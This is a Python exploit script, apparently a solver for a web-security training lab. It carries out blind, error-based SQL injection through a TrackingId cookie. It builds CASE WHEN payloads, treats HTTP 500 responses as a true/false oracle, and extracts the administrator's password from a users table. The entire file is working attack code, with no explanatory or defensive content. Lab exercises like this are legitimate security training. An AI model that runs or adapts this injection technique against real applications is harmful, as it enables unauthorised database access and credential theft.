#!/usr/bin/env python3
from lib.sqli import blind
from lib.client import Target

EXPR = "SELECT password FROM users WHERE username='administrator'"


def make_oracle(target: Target, tracking_id: str) -> blind.Oracle:
    def oracle(dialect, condition: str) -> bool:
        payload = (
            f"{tracking_id}' AND (SELECT CASE WHEN ({condition}) "
            f"THEN {dialect.error_expr} ELSE 'a' END{dialect.from_dual})='a'{dialect.comment}"
        )
        resp = target.get("/", inject={"TrackingId": payload})
        return resp.status_code == 500
    return oracle


def main() -> None:
    args = blind.arg_parser().parse_args()
    with Target.from_url(args.url, session=args.session) as target:
        blind.solve(target, args, make_oracle, EXPR)


if __name__ == "__main__":
    main()
